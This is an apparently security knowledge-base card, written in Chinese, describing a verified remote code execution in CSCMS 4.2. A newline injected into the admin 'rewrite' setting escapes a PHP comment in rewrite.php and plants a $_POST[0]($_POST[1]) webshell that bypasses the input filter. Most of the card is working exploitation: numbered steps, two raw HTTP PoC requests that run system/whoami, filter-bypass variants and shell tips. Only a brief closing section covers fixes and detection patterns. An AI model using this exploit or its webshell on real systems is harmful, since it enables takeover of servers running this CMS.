---
id: web-php-rce-cscms-plugins-setting-save-rewrite-file-write
title: CSCMS 4.2 后台插件 setting_save 经 _route_file/write_file 写 rewrite.php：note 换行跳出注释注入代码，动态函数 $_POST[0]($_POST[1]) 绕过转义 RCE
type: scenario
domain: web
path: web/php/rce
technique: cscms-plugin-setting-route-file-newline-inject-dynamic-call-rce
aliases:
- CSCMS 文件覆盖 getshell
- _route_file 换行注入
- write_file 写 rewrite.php
- rewrite.php 代码执行
- $_POST[0]($_POST[1]) 动态函数
- 后台伪静态配置写马
tags:
- php
- cms
- file-write
- code-injection
- rce
- source-audit
- cscms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: Cscms 4.2（原文审计版本）
verification:
  verified_by: verifier-V843
  verified_at: '2026-11-16T03:24:23+08:00'
  notes: 已对照原文与24张图核对；setting_save 的 rewrite post、Web_Mode==2 分支 note name/url、_route_file 注释拼接、%0a 换行写入 rewrite.php(img17-18)、前端 /index.php/123456/home/dance 包含执行 var_dump(md5(1))(img20)、system(whoami) 被转义为 system&#40;whoami&#41;(img23)、$_POST[0]($_POST[1]) 动态调用回显 desktop-tmiq9gm\administrator(img24)均一致。affected_versions 原文明确写版本4.2，已按原文标记
---

## 一句话结论

CSCMS 4.2 后台音乐插件「板块配置 → 运行模式（伪静态）」提交的 `rewrite[a][url]` 会被 `Plugins->setting_save` 取为 `$note[...]['url']`，传入 `_route_file()` 拼进 `upload/cscms/config/dance/rewrite.php` 的 `//` 注释之后；在值中注入 `%0a` 换行即可跳出注释写入 PHP 代码，保存后由前台个人中心音乐页 `index.php/<uid>/home/dance` 包含执行。后台输入过滤会把 `system(...)` 之类函数调用转义为 `system&#40;...&#41;`，但写入 `$_POST[0]($_POST[1]);` 这种动态函数调用不受影响，请求 `0=system&1=whoami` 即可 RCE（原文回显 `desktop-tmiq9gm\administrator`）。

## 原理

- **写入链**：`upload/plugins/sys/admin/Plugins.php` 的 `setting_save()` 从 `$rewrite = $this->input->post('rewrite', true)` 取数组，在 `$Web_Mode==2` 分支里对每个规则设置 `$note[$preg]['name'] = $rewrite[$key]['title'];`、`$note[$preg]['url'] = $rewrite[$key]['url'];`，最后调用 `$this->_route_file(CSCMS.dir.FGF.'rewrite.php', $data, $note, $dir);`。
- **_route_file 拼接方式**：生成 `$string = '<?php' ...` 后遍历数据，每行形如：
  `$route['<key>'] = '<val>'; // <note name> 对应规则:<note url>\n`
  其中 note 的 name/url 位于 `//` 行注释之后，本应无害。
- **换行跳出注释**：note 的 url 来自 POST，输入 `%0a`（换行）后拼接结果变为：
  `$route['a'] = ''; // 对应规则:`
  `var_dump(md5(1));`
  换行后的内容成为独立 PHP 语句，`write_file()`（`common_helper.php`，`fopen`+`fwrite`+`flock`）把整段写入 `rewrite.php`。
- **为什么能执行**：前台个人中心音乐页 `/index.php/<uid>/home/dance` 会 `include` 该 `rewrite.php`（页面源码行号显示 `G:\source\Cscms_4.2\upload\cscms\config\dance\rewrite.php:9`），注入的 `var_dump(md5(1))` 随即执行，证明文件写入到代码执行链路成立；该页面需要注册一个普通会员账号。
- **输入过滤与绕过**：`input->post('rewrite', true)` 的过滤会把函数调用形态转义：写入 `system(whoami);` 后文件内容变成 `system&#40;whoami&#41;;`，`eval`、`shell_exec` 等同样被转义，无法直接函数调用（作者未贴出过滤源码，只给出实测结果；`assert` 未被转义但因 PHP 7 语义问题不好用）。改为写入 `$_POST[0]($_POST[1]);`：函数名来自 POST 数组元素，文本中不存在被过滤的「函数名+括号」形态，过滤未改写它；随后 `POST /index.php/<uid>/home/dance`，body `0=system&1=whoami`，动态调用 `system('whoami')` 执行命令。
- **前置条件**：写入动作需要后台会话（管理员）；触发包含需要一个已注册会员账号（前台开放注册）。写入文件路径固定为音乐插件目录下的 `rewrite.php`，并被前台音乐页包含。

## 触发条件

- 目标为 CSCMS 4.2，音乐插件存在且启用伪静态配置（`dir=dance`，`Web_Mode=2`）。
- 攻击者拥有后台管理员会话（或后台鉴权可绕过）。
- `upload/cscms/config/dance/` 目录对 Web 进程可写；前台个人中心音乐页会包含 `rewrite.php`。
- 需要能注册/拥有一个前台会员账号以访问 `index.php/<uid>/home/dance` 触发执行。
- 输入过滤未覆盖 `$_POST[...](...)` 动态函数调用形态（原文环境成立）。

## 利用步骤

1. 登录后台，进入「音乐 → 板块配置 → 运行模式」，选择「伪静态」，提交并抓包，得到 `POST /admin.php/plugins/setting_save`。
2. 先写入探针验证：body 使用 `dir=dance&Web_Mode=2&rewrite[a][url]=%0avar_dump(md5(1));`，提交后查看 `upload/cscms/config/dance/rewrite.php` 是否出现新行 `var_dump(md5(1));`。
3. 注册前台会员（如账号 123456，UID 1），访问个人中心音乐页 `/index.php/<uid>/home/dance`，页面输出 `string(32) "c4ca4238a0b923820dcc509a6f75849b"` 即代码执行成功。
4. 直接写 `system(whoami);` 会被过滤成 `system&#40;whoami&#41;;`，改用动态函数：`rewrite[a][url]=%0a$_POST[0]($_POST[1]);`。
5. 访问 `/index.php/<uid>/home/dance`，POST body `0=system&1=whoami`（可换 `0=system&1=whoami`、`0=assert&1=...` 等），命令回显在页面。
6. 如需交互 shell，把 `0` 设为 `system` 并传完整命令，或写入更灵活的动态调用（如 `$_POST[0]($_POST[1]);` 配合 `0=system&1=cmd`）。
7. 清理：重新提交正常伪静态规则覆盖 `rewrite.php` 中的注入内容。

## PoC

写入并触发代码执行（原文流程）：

```http
POST /admin.php/plugins/setting_save HTTP/1.1
Host: target
Cookie: cscms_session=<后台会话>
Content-Type: application/x-www-form-urlencoded

dir=dance&Web_Mode=2&rewrite[a][url]=%0a$_POST[0]($_POST[1]);
```

```http
POST /index.php/123456/home/dance HTTP/1.1
Host: target
Cookie: cscms_session=<任意会员会话>
Content-Type: application/x-www-form-urlencoded

0=system&1=whoami
```

响应回显 `desktop-tmiq9gm\administrator`（原文实测）。探针版（写入 `var_dump(md5(1));`）访问同一页面会输出 `string(32) "c4ca4238a0b923820dcc509a6f75849b"`。

## 变体与关联

- 同 CMS 的后台采集 SSRF 见 `web-generic-ssrf-cscms-admin-collect-cjurl-curl`，两者同为后台功能缺少服务端校验，可组合使用。
- 同类「配置/模板写入名为注释或字符串的 PHP 文件 → include 执行」：[[web-php-rce-cmseasy-thirdparty-header-footer-write-php]]、[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]、[[web-php-rce-dedecms-homepageset-task-do-stored-file-write]]；本卡差异在注释换行跳出与 `$_POST[0]($_POST[1])` 动态函数过滤绕过。
- 变体：note 的 `name`（`$rewrite[$key]['title']`）同样拼在注释后，换行注入点不限于 url；`dir` 参数若可穿越可改变落盘目录（原文未验证）。
- 变体：过滤绕过还可尝试大写/拼接函数名、`call_user_func`、`assert`、`$GLOBALS['func'](...)` 等动态调用；本卡已验证 `$_POST[0]($_POST[1])` 形态。
- 边界：`upload/cscms/config/dance/rewrite.php` 不可写、音乐插件未启用、输入过滤覆盖动态调用、PHP 配置禁止动态函数调用时失效。

## 检测与防御

- 修复：不要把请求参数拼进 PHP 配置文件；伪静态规则使用严格白名单字符（禁止换行、分号、引号、`$` 等），写文件前对生成内容做语法/模板校验，或改用 JSON/数组配置文件而非 PHP 代码。
- 输出编码不等于输入过滤：后台 `input->post(..., true)` 只做浅层转义，不能作为防代码注入手段；禁止把用户输入写入注释/字符串拼接的代码文件。
- 检测：`setting_save` 请求的 `rewrite[*][title/url]` 中出现 `%0a`、`\n`、`$`、`(`、`;`；`upload/cscms/config/*/rewrite.php` 文件内容异常变化；前台音乐页请求出现 `0=system` 等动态调用参数；Web 进程派生 `cmd.exe`/`whoami`。
- 加固：配置文件目录禁止 Web 直接访问并设为只读或发布时重建；后台操作二次确认与审计；对 `include` 的配置文件做完整性校验。
